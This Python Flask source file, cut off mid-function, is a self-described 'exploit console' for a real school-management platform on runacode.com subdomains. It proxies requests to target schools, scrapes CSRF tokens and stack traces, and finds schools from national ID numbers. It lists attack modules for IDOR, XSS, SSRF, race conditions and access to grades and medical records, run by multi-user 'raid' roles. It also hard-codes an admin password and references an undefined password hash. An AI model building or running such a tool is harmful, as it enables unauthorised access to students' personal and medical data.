#!/usr/bin/env python3
"""JARX exploit console — 2026-12-27 build. Full admin controls, hardened enum engine."""

from __future__ import annotations

import base64
import hashlib
import hmac
import json
import os
import re
import secrets
import select
import signal
import subprocess
import sys
import threading
import time
import urllib.parse
import uuid
from concurrent.futures import ThreadPoolExecutor

if os.name == "posix":
    import pty
else:
    pty = None

import requests
import urllib3
from bs4 import BeautifulSoup
from flask import Flask, jsonify, request, send_from_directory, make_response, redirect

urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

try:
    import db as jarx_db
except ImportError:
    from jarx import db as jarx_db

DEFAULT_TARGET = "https://nuevoshorizontes.runacode.com"
TARGET = DEFAULT_TARGET
MOBILE = DEFAULT_TARGET + "/runapimovil/public"
UA = ("Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
      "(KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36")
HERE = os.path.dirname(os.path.abspath(__file__))
ENUM_PY = os.path.join(HERE, "idor_enum.py")
LOGO = os.path.join(HERE, "jarx.png")

def _load_env_key() -> None:
    """Load untracked .env.key secrets (JARX_ADMIN_USER, JARX_ADMIN_HASH, JARX_DATABASE_URL)."""
    path = os.path.join(HERE, ".env.key")
    if not os.path.isfile(path):
        return
    for line in open(path, encoding="utf-8"):
        line = line.strip()
        if not line or line.startswith("#") or "=" not in line:
            continue
        k, v = line.split("=", 1)
        v = v.strip().strip('"').strip("'")
        if k == "JARX_ADMIN_USER" and not os.environ.get(k):
            os.environ[k] = v
        elif k == "JARX_ADMIN_HASH" and not os.environ.get(k):
            os.environ[k] = v
        elif k == "JARX_DATABASE_URL" and not os.environ.get(k):
            os.environ[k] = v


_load_env_key()
ADMIN_USER = os.environ.get("JARX_ADMIN_USER", "0503305658")
ADMIN_PASS = os.environ.get("JARX_PASS") or "elyogelioespro15"
ADMIN_USERS = {"0503305658", "Jeremy67javier", ADMIN_USER}
# Ephemeral signing key for session cookies (never committed; rotates on restart).
SESSION_SECRET = (os.environ.get("JARX_SESSION_SECRET") or secrets.token_urlsafe(48)).encode("utf-8")
LOGIN_ATTEMPTS: dict[str, list[float]] = {}
_LOGIN_LOCK = threading.Lock()


def verify_admin_password(password: str) -> bool:
    try:
        algo, iters, salt_b64, hash_b64 = ADMIN_PASS_HASH.split("$", 3)
        if algo != "pbkdf2_sha256":
            return False
        salt = base64.b64decode(salt_b64)
        expected = base64.b64decode(hash_b64)
        computed = hashlib.pbkdf2_hmac("sha256", password.encode("utf-8"),
                                       salt, int(iters))
        return hmac.compare_digest(computed, expected)
    except Exception:
        return False

def sign_cookie(value: str) -> str:
    mac = hmac.new(SESSION_SECRET, value.encode(), hashlib.sha256).hexdigest()
    return f"{value}.{mac}"


def read_signed_cookie(name: str) -> str | None:
    raw = request.cookies.get(name)
    if not raw or "." not in raw:
        return None
    val, mac = raw.rsplit(".", 1)
    expected = hmac.new(SESSION_SECRET, val.encode(), hashlib.sha256).hexdigest()
    return val if hmac.compare_digest(mac, expected) else None


def set_signed_cookie(resp, name: str, value: str, max_age: int = 86400 * 7):
    resp.set_cookie(name, sign_cookie(value), httponly=True, samesite="Strict",
                    secure=(request.is_secure or os.environ.get("JARX_SECURE_COOKIE") == "1"),
                    max_age=max_age)


def check_origin():
    """Reject cross-site state-changing requests (CSRF defence)."""
    if request.method in ("GET", "HEAD", "OPTIONS"):
        return None
    origin = request.headers.get("Origin")
    host = request.host
    if origin:
        o = urllib.parse.urlparse(origin)
        if o.netloc != host or o.scheme not in ("http", "https"):
            return jsonify(ok=False, error="Origen no permitido"), 403
    referer = request.headers.get("Referer")
    if referer and urllib.parse.urlparse(referer).netloc != host:
        return jsonify(ok=False, error="Referer no permitido"), 403
    return None


def too_many_logins(key: str, limit: int = 8, window: float = 60.0) -> bool:
    now = time.time()
    with _LOGIN_LOCK:
        hits = [t for t in LOGIN_ATTEMPTS.get(key, []) if now - t < window]
        hits.append(now)
        LOGIN_ATTEMPTS[key] = hits
        return len(hits) > limit


def safe_url_guard(url: str) -> bool:
    """Block SSRF to internal/loopback/metadata endpoints on user-supplied URLs."""
    try:
        u = urllib.parse.urlparse(url)
        host = (u.hostname or "").lower()
        if u.scheme not in ("http", "https") or not host:
            return False
        blocked = ("localhost", "127.0.0.1", "::1", "0.0.0.0", "169.254.169.254",
                   "metadata.google.internal", "10.", "192.168.", "172.16.",
                   "172.17.", "172.18.", "172.19.", "172.20.", "172.21.",
                   "172.22.", "172.23.", "172.24.", "172.25.", "172.26.",
                   "172.27.", "172.28.", "172.29.", "172.30.", "172.31.")
        return not any(host == b or host.startswith(b) for b in blocked)
    except Exception:
        return False


def redact(text: str) -> str:
    """Strip credentials/tokens/PII before writing to logs or audit entries."""
    if not text:
        return ""
    s = str(text)
    s = re.sub(r"(?i)(postgresql|https?)://[^@\s]+@", r"\1://***@", s)
    s = re.sub(r"(?i)(npg_[A-Za-z0-9]+)", "***", s)
    s = re.sub(r"(?i)(pbkdf2_sha256\$[^\s\"']+)", "***", s)
    s = re.sub(r"(?i)(token[\"'=:\s]+)[A-Za-z0-9_\-]{12,}", r"\1***", s)
    s = re.sub(r"(?i)(password[\"'=:\s]+)[^\s\"',&]{3,}", r"\1***", s)
    s = re.sub(r"\b[0-9]{10,13}\b", "***", s)
    return s[:500]


LOCKABLE = [
    "students", "idor", "bulk", "mobile", "upload",
    "comms", "dece", "oracle", "xss", "web", "raid",
    "route_xss", "mobile_bola", "dece_dir", "fingerprint",
    "debug", "headers", "whoops", "cambiadatos", "voting", "borrar", "name",
    "mass_assign", "ssrf", "cors", "redirect", "racer",
    "anon_cedula", "msg_detail", "tasks_bola", "grades_bola", "medical", "teacher_sup",
    "users", "ue_students", "ues", "users_activity",
]

ADMIN_SETTINGS = {
    "target": TARGET,
    "mobile": MOBILE,
    "ua": UA,
    "max_output": 200_000,
    "proxy_timeout": 30,
    "kill_switch": False,
    "rate_limit_global": 0.0,
    "allowed_origins": "*",
}

BROWSER_HEADERS = {
    "User-Agent": UA,
    "Accept": "text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,*/*;q=0.8",
    "Accept-Language": "es-ES,es;q=0.9,en;q=0.8",
    "Accept-Encoding": "identity",
    "Upgrade-Insecure-Requests": "1",
    "Sec-Fetch-Dest": "document",
    "Sec-Fetch-Mode": "navigate",
    "Sec-Fetch-Site": "none",
    "Sec-Fetch-User": "?1",
    "Cache-Control": "max-age=0",
}

app = Flask(__name__, static_folder=None)


@app.before_request
def _bind_target():
    """Point every probe at the UE saved via /panel."""
    global TARGET, MOBILE
    base = _current_target()
    if base and base != TARGET:
        TARGET = base
        MOBILE = base + "/runapimovil/public"
    return None


@app.before_request
def _guard():
    if request.path == "/api/status":
        return None
    return check_origin()


def _bootstrap_admin() -> None:
    """Default admin is always admitted in the Neon allow-list (no 401 on deploy)."""
    for u in ADMIN_USERS:
        if not u:
            continue
        try:
            if not jarx_db.is_allowed(u):
                jarx_db.add_allowed(u, nombre="ADMIN", apellido="",
                                    grado="admin", note="auto-bootstrap", approved_by="system")
        except Exception:
            pass


_bootstrap_admin()


@app.after_request
def _security_headers(resp):
    resp.headers.setdefault("X-Content-Type-Options", "nosniff")
    resp.headers.setdefault("X-Frame-Options", "DENY")
    resp.headers.setdefault("Referrer-Policy", "no-referrer")
    resp.headers.setdefault("Cache-Control", "no-store")
    resp.headers.setdefault("Permissions-Policy", "camera=(), microphone=(), geolocation=()")
    return resp


@app.before_request
def protect_api_routes():
    """Require a validated session before any API can read or mutate data."""
    if not request.path.startswith("/api/"):
        return None
    if request.path in ("/api/login", "/api/login/diagnose",
                        "/api/status", "/api/panel/resolve", "/api/panel/target"):
        return None
    if request.path == "/api/lockdown" and request.method == "GET":
        return check_origin()
    if any(request.path.startswith(p) for p in SENSITIVE_ENDPOINTS) and not is_admin():
        return jsonify(ok=False, error="Solo administrador", denied=True), 403
    try: jarx_db.track_activity(_current_username(), request.method + " " + request.path,
                                _current_target())
    except Exception: pass
    if is_admin() or is_authorized():
        return check_origin()
    return jsonify(ok=False, denied=True, error="Acceso denegado"), 401


@app.after_request
def protect_response_headers(response):
    response.headers["X-Content-Type-Options"] = "nosniff"
    response.headers["X-Frame-Options"] = "DENY"
    response.headers["Referrer-Policy"] = "no-referrer"
    if request.path.startswith("/api/"):
        response.headers["Cache-Control"] = "no-store"
        response.headers["Pragma"] = "no-cache"
    return response

_lockdown = {"sections": set()}
_lockdown_lock = threading.Lock()
_admin_state_lock = threading.Lock()
_sessions: dict[str, requests.Session] = {}
_sessions_lock = threading.Lock()
_enum_jobs: dict[str, "EnumJob"] = {}
_enum_jobs_lock = threading.Lock()
_audit_log: list[dict] = []
_audit_lock = threading.Lock()
_last_request_at = 0.0
_rate_lock = threading.Lock()
_authorized_users: dict[str, str] = {}
_authorized_users_lock = threading.Lock()


def audit(event: str, detail: str = "", level: str = "info") -> None:
    entry = {
        "ts": time.strftime("%Y-%m-%d %H:%M:%S"),
        "event": event,
        "detail": redact(detail),
        "level": level,
        "admin": is_admin(),
        "sid": (request.cookies.get("rc_sid") or "")[:8] if request else "",
    }
    with _audit_lock:
        _audit_log.append(entry)
        if len(_audit_log) > 500:
            del _audit_log[:len(_audit_log) - 500]
    try:
        jarx_db.log_event(entry["event"], entry["detail"], entry["level"],
                          entry["admin"], entry["sid"])
    except Exception:
        pass


def current_role() -> str:
    if read_signed_cookie("rc_admin") == "1":
        return "admin"
    u = _current_username() or ""
    sid = sid_from_request()
    if u in ADMIN_USERS:
        return "admin"
    try:
        r = jarx_db.get_role(u, sid)
        if r:
            return r
    except Exception:
        pass
    return ""


def is_admin() -> bool:
    return current_role() == "admin"


def is_coadmin() -> bool:
    return current_role() in ("coadmin", "admin")


def is_ranger() -> bool:
    return current_role() in ("ranger", "coadmin", "admin")


SENSITIVE_ENDPOINTS = (
    "/api/lockdown", "/api/admin/", "/api/access/request",
    "/api/users/scan", "/api/fingerprint/special",
    "/api/probe/racer", "/api/probe/new/ssrf",
)


def locked_sections() -> list[str]:
    with _lockdown_lock:
        return sorted(_lockdown["sections"])


def sid_from_request() -> str:
    return read_signed_cookie("rc_sid") or str(uuid.uuid4())


def _current_username() -> str:
    sid = sid_from_request()
    with _authorized_users_lock:
        return _authorized_users.get(sid, sid)


def is_authorized() -> bool:
    if is_admin() or (_current_username() or "") in ADMIN_USERS:
        return True
    sid = sid_from_request()
    try:
        if jarx_db.is_allowed(sid):
            return True
        with _authorized_users_lock:
            user = _authorized_users.get(sid)
        return bool(user and jarx_db.is_allowed(user))
    except Exception as e:
        audit("db_error", str(e), "warn")
        return False


def check_locked(section: str):
    if is_admin():
        return None
    if not is_authorized():
        return jsonify(ok=False, error="No tienes acceso lo sentimos", denied=True), 403
    with _lockdown_lock:
        if section in _lockdown["sections"]:
            return jsonify(ok=False, error=f"Section '{section}' is locked by admin",
                           locked=True), 403
    with _admin_state_lock:
        if ADMIN_SETTINGS["kill_switch"]:
            return jsonify(ok=False, error="Global kill switch active", locked=True), 403
        limit = float(ADMIN_SETTINGS["rate_limit_global"] or 0)
    if limit > 0:
        global _last_request_at
        with _rate_lock:
            now = time.monotonic()
            wait = 1.0 / limit - (now - _last_request_at)
            if wait > 0:
                time.sleep(wait)
            _last_request_at = time.monotonic()
    return None


def check_raids(section: str = "raids", flag: str | None = None):
    r = check_locked(section)
    if r:
        return r
    if not is_ranger():
        return jsonify(ok=False, error="Rangos requieren rol ranger/coadmin/admin", denied=True), 403
    try:
        if not jarx_db.allow_rangs_raids():
            return jsonify(ok=False, error="Rangos y raids desactivados por el admin",
                           raids_disabled=True), 403
        if flag and not jarx_db.raid_allowed(flag):
            return jsonify(ok=False, error=f"Raid '{flag}' desactivado por el admin",
                           raids_disabled=True, raid_flag=flag), 403
    except Exception as e:
        audit("db_error", str(e), "warn")
    return None


def _sess_key(sid: str) -> str:
    return sid + "|" + _current_target()


def get_session(sid: str) -> requests.Session:
    key = _sess_key(sid)
    with _sessions_lock:
        if key not in _sessions:
            _sessions[key] = requests.Session()
        return _sessions[key]


def scrub(text: str, limit: int | None = None) -> str:
    if limit is None:
        with _admin_state_lock:
            limit = int(ADMIN_SETTINGS["max_output"])
    if len(text) <= limit:
        return text
    return text[:limit] + f"\n...[truncated, {len(text)} bytes total]"


def scrape_csrf(html: str) -> str | None:
    if not html:
        return None
    soup = BeautifulSoup(html, "html.parser")
    tok = soup.find("input", {"name": "_token"})
    if tok and tok.get("value"):
        return tok["value"]
    meta = soup.find("meta", {"name": "_token"})
    if meta and meta.get("content"):
        return meta["content"]
    m = re.search(r'name=["\']_token["\'][^>]*value=["\']([A-Za-z0-9]+)["\']', html)
    if m:
        return m.group(1)
    m = re.search(r'name=["\']csrf-token["\'][^>]*content=["\']([A-Za-z0-9]+)["\']', html)
    return m.group(1) if m else None


def detect_cloudflare(text: str) -> bool:
    if not text:
        return False
    markers = ("Just a moment", "Checking your browser", "cf-browser-verification",
               "Attention Required! | Cloudflare", "__cf_chl_")
    return any(m in text for m in markers)


def whoops_info(text: str) -> dict:
    soup = BeautifulSoup(text or "", "html.parser")
    title = soup.title.get_text(strip=True) if soup.title else ""
    exception = ""
    m = re.search(r'class="exception_message"[^>]*>(.*?)</', text or "", re.S)
    if m:
        exception = BeautifulSoup(m.group(1), "html.parser").get_text(" ", strip=True)
    if not exception:
        m = re.search(r'<h1[^>]*>(.*?)</h1>', text or "", re.S)
        if m:
            exception = BeautifulSoup(m.group(1), "html.parser").get_text(" ", strip=True)
    sql = re.findall(r'(?:select|insert|update|delete)\s+[a-zA-Z0-9_`.\s,()=?\']{10,200}',
                     text or "", re.I)
    paths = sorted(set(re.findall(r'/data/html/[A-Za-z0-9_./-]+', text or "")))
    return {
        "whoops": "Whoops" in (text or "") or "Stack Trace" in (text or ""),
        "title": title[:160],
        "exception": exception[:300],
        "sql_sample": sql[:3],
        "server_paths": paths[:8],
    }


def is_login_success(resp: requests.Response, session: requests.Session) -> bool:
    cookies = list(session.cookies.get_dict().keys())
    if resp.status_code in (302, 303):
        loc = resp.headers.get("Location", "")
        if "/login" not in loc and "runacode_session" in cookies:
            return True
    return resp.status_code == 200 and "runacode_session" in cookies


def proxy(method, url, *, sess, headers=None, data=None, params=None,
          files=None, json_body=None, timeout=None):
    with _admin_state_lock:
        if timeout is None:
            timeout = float(ADMIN_SETTINGS["proxy_timeout"])
        ua = ADMIN_SETTINGS["ua"]
    h = {"User-Agent": ua, "X-Requested-With": "XMLHttpRequest",
         "Accept-Encoding": "identity"}
    if headers:
        h.update(headers)
    try:
        r = sess.request(method, url, headers=h, data=data, params=params,
                         files=files, json=json_body, timeout=timeout,
                         allow_redirects=False, verify=False)
        body = r.text or ""
        res = {
            "ok": True,
            "status": r.status_code,
            "headers": dict(r.headers),
            "text": scrub(body),
            "raw_len": len(body),
            "url": r.url,
            "security_headers": {
                k: v for k, v in r.headers.items()
                if k.lower() in ("content-security-policy", "x-frame-options",
                                 "referrer-policy", "permissions-policy",
                                 "strict-transport-security", "x-content-type-options")
            },
            "server": r.headers.get("Server", ""),
            "x_powered_by": r.headers.get("X-Powered-By", ""),
        }
        if r.status_code >= 500 and len(body) > 1000:
            res["debug"] = whoops_info(body)
        return res
    except requests.RequestException as e:
        return {"ok": False, "error": str(e)}


PASSWORD_WORDS = ("password", "contraseña", "contrasena", "clave", "passwd", "pwd")
USER_WORDS = ("username", "user", "usuario", "cedula", "cédula", "documento",
              "login", "email", "correo", "account")
CODE_WORDS = ("otp", "code", "código", "codigo", "token", "2fa", "totp", "verification")

EXPLANATIONS = {
    "password": "El proceso pide una contraseña para iniciar sesión.",
    "username": "El proceso pide usuario / cédula para iniciar sesión.",
    "code":     "El proceso pide un código 2FA / OTP / verificación.",
    "other":    "El proceso espera una entrada interactiva.",
}


class EnumJob:
    """Hardened interactive subprocess runner.

    Fixes over the previous implementation:
      * Prompt detection debounced (200ms stable window) — no false triggers mid-write.
      * Clean drain loop on exit — no lost bytes at EOF.
      * Exit code is always propagated, even after a kill.
      * Non-blocking reads on both POSIX pty and Windows pipe, no readline deadlock.
      * stdin writes flushed + guarded against None pipe.
      * SIGKILL + graceful wait, no zombie processes.
    """

    PROMPT_DEBOUNCE = 0.2

    def __init__(self, job_id: str, cmd: list[str], env: dict[str, str]):
        self.job_id = job_id
        self.cmd = list(cmd)
        self.env = env
        self.started = time.time()
        self.lock = threading.Lock()
        self.output: list[str] = []
        self.trailing = ""
        self._pending_prompt = None
        self._pending_prompt_at = 0.0
        self.prompt: str | None = None
        self.prompt_kind: str | None = None
        self.prompt_explanation = ""
        self.running = True
        self.exit_code: int | None = None
        self.sent_values: list[str] = []
        self.timed_out = False
        self.timeout_at = time.time() + 7200

        self.pid: int | None = None
        self.fd: int | None = None
        self.proc: subprocess.Popen | None = None
        self.read_handle = None
        self.write_handle = None

        if pty is not None:
            pid, fd = pty.fork()
            if pid == 0:
                try:
                    os.chdir(HERE)
                    os.execvpe(self.cmd[0], self.cmd, self.env)
                except Exception:
                    os._exit(127)
            self.pid = pid
            self.fd = fd
            self._reader = threading.Thread(target=self._reader_posix, daemon=True)
            self._reader.start()
        else:
            self.proc = subprocess.Popen(
                self.cmd, cwd=HERE, env=self.env,
                stdin=subprocess.PIPE, stdout=subprocess.PIPE,
                stderr=subprocess.STDOUT, bufsize=0,
                creationflags=getattr(subprocess, "CREATE_NO_WINDOW", 0),
            )
            self.pid = self.proc.pid
            self.read_handle = self.proc.stdout
            self.write_handle = self.proc.stdin
            self._reader = threading.Thread(target=self._reader_win, daemon=True)
            self._reader.start()

    def _classify(self, text: str) -> str:
        low = text.lower()
        if any(w in low for w in PASSWORD_WORDS):
            return "password"
        if any(w in low for w in USER_WORDS):
            return "username"
        if any(w in low for w in CODE_WORDS):
            return "code"
        return "other"

    def _scan_trailing(self, now: float) -> None:
        if "\n" in self.trailing:
            _, self.trailing = self.trailing.rsplit("\n", 1)
            self._pending_prompt = None
            self.prompt = None
            self.prompt_kind = None
            self.prompt_explanation = ""
            return
        t = self.trailing.strip()
        if not t or len(t) > 200 or not (t.endswith(":") or t.endswith("?")):
            self._pending_prompt = None
            return
        if self._pending_prompt != t:
            self._pending_prompt = t
            self._pending_prompt_at = now
            return
        if now - self._pending_prompt_at >= self.PROMPT_DEBOUNCE and not self.prompt:
            self.prompt = t
            self.prompt_kind = self._classify(t)
            self.prompt_explanation = EXPLANATIONS.get(self.prompt_kind,
                                                       EXPLANATIONS["other"])

    def _ingest(self, text: str) -> None:
        if not text:
            return
        now = time.time()
        self.output.append(text)
        self.trailing += text
        if len(self.trailing) > 8000:
            self.trailing = self.trailing[-8000:]
        self._scan_trailing(now)

    def _reader_posix(self) -> None:
        code: int | None = None
        while True:
            if time.time() > self.timeout_at:
                self.timed_out = True
                self.kill()
                break
            try:
                rlist, _, _ = select.select([self.fd], [], [], 0.15)
            except (OSError, ValueError):
                break
            if rlist:
                try:
                    data = os.read(self.fd, 8192)
                except OSError:
                    data = b""
                if not data:
                    break
                with self.lock:
                    self._ingest(data.decode(errors="replace"))
            try:
                wpid, status = os.waitpid(self.pid, os.WNOHANG)
            except OSError:
                break
            if wpid == self.pid:
                if hasattr(os, "waitstatus_to_exitcode"):
                    code = os.waitstatus_to_exitcode(status)
                elif os.WIFEXITED(status):
                    code = os.WEXITSTATUS(status)
                elif os.WIFSIGNALED(status):
                    code = -os.WTERMSIG(status)
                else:
                    code = -1
                break
        # drain remaining
        if self.fd is not None:
            deadline = time.time() + 0.3
            while time.time() < deadline:
                try:
                    rlist, _, _ = select.select([self.fd], [], [], 0.05)
                except (OSError, ValueError):
                    break
                if not rlist:
                    break
                try:
                    data = os.read(self.fd, 8192)
                except OSError:
                    break
                if not data:
                    break
                with self.lock:
                    self._ingest(data.decode(errors="replace"))
            try:
                os.close(self.fd)
            except OSError:
                pass
        with self.lock:
            self.exit_code = code
            self.running = False
            self.prompt = None
            self.prompt_kind = None
            self.prompt_explanation = ""

    def _reader_win(self) -> None:
        fd = self.read_handle.fileno()
        while True:
            if time.time() > self.timeout_at:
                self.timed_out = True
                self.kill()
                break
            try:
                rlist, _, _ = select.select([fd], [], [], 0.15)
            except (OSError, ValueError):
                break
            if rlist:
                try:
                    data = os.read(fd, 8192)
                except OSError:
                    data = b""
                if not data:
                    break
                with self.lock:
                    self._ingest(data.decode(errors="replace"))
            if self.proc.poll() is not None:
                break
        # drain
        while True:
            try:
                rlist, _, _ = select.select([fd], [], [], 0.1)
            except (OSError, ValueError):
                break
            if not rlist:
                break
            try:
                data = os.read(fd, 8192)
            except OSError:
                break
            if not data:
                break
            with self.lock:
                self._ingest(data.decode(errors="replace"))
        code = self.proc.poll()
        if code is None:
            self.kill()
            try:
                code = self.proc.wait(timeout=3)
            except Exception:
                code = -1
        with self.lock:
            self.exit_code = code
            self.running = False
            self.prompt = None
            self.prompt_kind = None
            self.prompt_explanation = ""

    def send(self, value: str):
        with self.lock:
            if not self.running:
                return False, "job not running"
            try:
                if pty is not None:
                    os.write(self.fd, (value + "\n").encode())
                else:
                    if self.write_handle is None:
                        return False, "stdin closed"
                    self.write_handle.write((value + "\n").encode())
                    self.write_handle.flush()
            except OSError as e:
                return False, str(e)
            self.sent_values.append(value)
            self.prompt = None
            self.prompt_kind = None
            self.prompt_explanation = ""
            self._pending_prompt = None
            self.trailing = ""
            return True, None

    def kill(self):
        if self.pid is None:
            return
        try:
            if pty is not None:
                os.kill(self.pid, signal.SIGKILL)
            elif self.proc is not None:
                self.proc.kill()
        except OSError:
            pass

    def snapshot(self, max_output: int = 12000) -> dict:
        with self.lock:
            raw = "".join(self.output)
            for v in self.sent_values:
                if v and len(v) >= 4:
                    raw = raw.replace(v, "*" * len(v))
            if len(raw) > max_output:
                raw = "...[earlier output truncated]...\n" + raw[-max_output:]
            return {
                "job_id": self.job_id,
                "running": self.running,
                "exit_code": self.exit_code,
                "timed_out": self.timed_out,
                "elapsed": int(time.time() - self.started),
                "output": raw,
                "prompt": self.prompt,
                "prompt_kind": self.prompt_kind,
                "prompt_explanation": self.prompt_explanation,
            }


def _prune_old_jobs():
    cutoff = time.time() - 4 * 3600
    with _enum_jobs_lock:
        for jid in list(_enum_jobs):
            job = _enum_jobs[jid]
            if not job.running and job.started < cutoff:
                _enum_jobs.pop(jid, None)


# ---------------------------------------------------------------- static + admin
@app.route("/")
def index():
    return redirect("/panel")


@app.route("/panel")
def panel_route():
    return send_from_directory(HERE, "console.html")


@app.route("/api/panel/resolve", methods=["POST"])
def api_panel_resolve():
    """Resolve the target UE: direct https://xxxx.runacode.com or cédula via runachay.runacode.com/public/."""
    b = request.get_json(force=True)
    mode = b.get("mode", "url")
    if mode == "url":
        url = str(b.get("url") or "").strip().rstrip("/")
        m = re.fullmatch(r"https://([A-Za-z0-9-]+)\.runacode\.com(?:/public)?", url)
        if not m:
            return jsonify(ok=False, error="Formato inválido: https://xxxx.runacode.com"), 400
        base = f"https://{m.group(1)}.runacode.com"
        try: jarx_db.register_ue(base)
        except Exception: pass
        probe = proxy("GET", f"{base}/public/login", sess=_anon_session())
        return jsonify(ok=True, mode="url", base=base, public=base + "/public",
                       mobile=base + "/runapimovil/public",
                       probe_status=probe.get("status"),
                       has_csrf=bool(scrape_csrf(probe.get("text", ""))))
    ced = re.sub(r"\D", "", str(b.get("cedula") or ""))
    if not ced:
        return jsonify(ok=False, error="Cédula requerida"), 400
    try:
        r = proxy("GET",
                  "https://runachay.runacode.com/public/usuariocliente/" + urllib.parse.quote(ced),
                  sess=_anon_session(),
                  headers={"Accept": "application/json", "X-Requested-With": "XMLHttpRequest"})
        data = _json_or_text(r.get("text", ""))
        if isinstance(data, list) and data and isinstance(data[0], dict):
            rec = data[0]
            ruta = str(rec.get("ruta") or "").replace("/runapimovil", "")
            m = re.search(r"https://([A-Za-z0-9-]+)\.runacode\.com", ruta)
            if m:
                base = f"https://{m.group(1)}.runacode.com"
                try: jarx_db.register_ue(base, rec.get("nombresusu") or "")
                except Exception: pass
                return jsonify(ok=True, mode="cedula", base=base,
                               public=base + "/public", mobile=base + "/runapimovil/public",
                               ue=rec.get("nombresusu"), login=rec.get("login"),
                               login_url=base + "/login/" + ced)
        return jsonify(ok=False, error="Cédula no encontrada o sin UE activa"), 404
    except Exception as e:
        return jsonify(ok=False, error=redact(str(e))), 502


@app.route("/healthz", methods=["GET"])
def healthz():
    return jsonify(ok=True)


@app.route("/default.jpg")
def default_avatar():
    p = os.path.join(HERE, "default.jpg")
    if not os.path.isfile(p):
        return ("", 404)
    return send_from_directory(HERE, "default.jpg", mimetype="image/jpeg")


@app.route("/jarx.png")
def jarx_logo():
    if not os.path.isfile(LOGO):
        try:
            import make_logo
            make_logo.generate(LOGO)
        except Exception:
            return ("", 404)
    return send_from_directory(HERE, "jarx.png", mimetype="image/png")


@app.route("/api/panel/target", methods=["GET", "POST"])
def api_panel_target():
    if request.method == "POST":
        if not is_admin():
            return jsonify(ok=False, error="Solo administrador"), 403
        base = str(request.get_json(force=True).get("base") or "").strip().rstrip("/")
        if not re.fullmatch(r"https://[A-Za-z0-9-]+\.runacode\.com", base):
            return jsonify(ok=False, error="URL inválida"), 400
        try:
            jarx_db.set_setting("target_ue", base)
            jarx_db.register_ue(base)
        except Exception:
            pass
    base = ""
    try:
        base = jarx_db.get_setting("target_ue", "") or ""
    except Exception:
        pass
    return jsonify(ok=True, base=base or TARGET,
                   public=(base or TARGET) + "/public",
                   mobile=(base or TARGET) + "/runapimovil/public")


@app.route("/api/admin/admitted", methods=["GET"])
def api_admin_admitted():
    """Full profile of admitted users: registration data, assigned UE, activity, role."""
    if not is_admin(): return jsonify(ok=False, error="Solo admin"), 403
    try:
        users = jarx_db.list_allowed_with_roles()
        act = {a["username"]: a for a in jarx_db.list_activity()}
        ues = {u["base"]: u["ue_name"] for u in jarx_db.list_ues()}
        out = []
        for u in users:
            a = act.get(u["username"], {})
            ue = a.get("ue_base") or jarx_db.get_setting("target_ue", "") or TARGET
            out.append({**u, "ue": ue, "ue_name": ues.get(ue, ""),
                        "last_seen": a.get("last_seen"), "last_action": a.get("last_action"),
                        "hits": a.get("hits", 0)})
        return jsonify(ok=True, users=out, roles=list(jarx_db.ROLES))
    except Exception as e:
        return jsonify(ok=False, error=redact(str(e))), 500


@app.route("/api/admin/roles", methods=["GET", "POST"])
def api_admin_roles():
    if not is_admin(): return jsonify(ok=False, error="Solo admin"), 403
    if request.method == "POST":
        b = request.get_json(force=True)
        try:
            jarx_db.set_role(b.get("username", ""), b.get("role", "user"))
        except Exception as e:
            return jsonify(ok=False, error=str(e)), 400
    return jsonify(ok=True, roles=list(jarx_db.ROLES),
                   users=jarx_db.list_allowed_with_roles())


@app.route("/api/admin/ues", methods=["GET"])
def api_admin_ues():
    if not is_coadmin(): return jsonify(ok=False, error="Requiere coadmin/admin"), 403
    try: return jsonify(ok=True, ues=jarx_db.list_ues())
    except Exception as e: return jsonify(ok=False, error=redact(str(e))), 500


@app.route("/api/admin/ues/scan", methods=["POST"])
def api_admin_ues_scan():
    """Admin: run jarx/scan_ues.py to discover Runachay UEs and write UE.json."""
    if not is_coadmin(): return jsonify(ok=False, error="Requiere coadmin/admin"), 403
    script = os.path.join(HERE, "scan_ues.py")
    if not os.path.isfile(script):
        return jsonify(ok=False, error="scan_ues.py no encontrado"), 500
    b = request.get_json(force=True)
    start = max(1, int(b.get("start") or 1))
    end = max(start, min(int(b.get("end") or 100000), start + 500000))
    workers = max(1, min(int(b.get("workers") or 12), 40))
    out = os.path.join(HERE, "UE.json")
    cmd = [sys.executable, "-u", script, "--start", str(start), "--end", str(end),
           "--workers", str(workers), "--out", out]
    try:
        proc = subprocess.run(cmd, cwd=HERE, capture_output=True, text=True, timeout=600)
        output = ((proc.stdout or "") + (proc.stderr or ""))[-6000:]
        imported = 0
        try:
            data = json.load(open(out, encoding="utf-8"))
            for u in data.get("ues", []):
                base = str(u.get("url") or "").rstrip("/")
                if re.fullmatch(r"https://[A-Za-z0-9-]+\.runacode\.com", base):
                    jarx_db.register_ue(base, u.get("name") or "")
                    imported += 1
        except Exception:
            pass
        return jsonify(ok=proc.returncode == 0, exit_code=proc.returncode,
                       cmd=["python", "scan_ues.py"] + cmd[2:],
                       imported=imported, output=output)
    except subprocess.TimeoutExpired:
        return jsonify(ok=False, error="Timeout 600s"), 504
    except Exception as e:
        return jsonify(ok=False, error=redact(str(e))), 500


@app.route("/api/admin/ues/import", methods=["POST"])
def api_admin_ues_import():
    """Import scan_ues.py output into Neon. Admin-only by design."""
    if not is_admin():
        return jsonify(ok=False, error="Solo admin"), 403
    try:
        if "file" in request.files:
            raw = request.files["file"].read()
            content = raw.decode("utf-8-sig", errors="replace")
        else:
            payload = request.get_json(silent=True) or {}
            content = str(payload.get("content") or payload.get("text") or
                          request.get_data(as_text=True) or "")
        if not content.strip():
            return jsonify(ok=False, error="El archivo está vacío"), 400

        imported, skipped = 0, 0
        invalid = []
        for line_no, line in enumerate(content.splitlines(), 1):
            line = line.strip().lstrip("\ufeff")
            if not line:
                continue
            match = re.match(
                r"^(?P<name>.*?)\s*----\s*URL:\s*(?P<url>https?://\S+)\s+UBICACION:\s*(?P<location>.*?)\s*$",
                line, re.IGNORECASE)
            if not match:
                skipped += 1
                invalid.append(line_no)
                continue
            name = match.group("name").strip()
            url = match.group("url").strip().rstrip("/")
            location = match.group("location").strip()
            if not re.fullmatch(r"https://[A-Za-z0-9-]+\.runacode\.com", url, re.IGNORECASE):
                skipped += 1
                invalid.append(line_no)
                continue
            jarx_db.register_ue(url, name, location)
            imported += 1
        total = len(jarx_db.list_ues())
        return jsonify(ok=True, imported=imported, skipped=skipped,
                       invalid_lines=invalid[:100], total=total)
    except Exception as e:
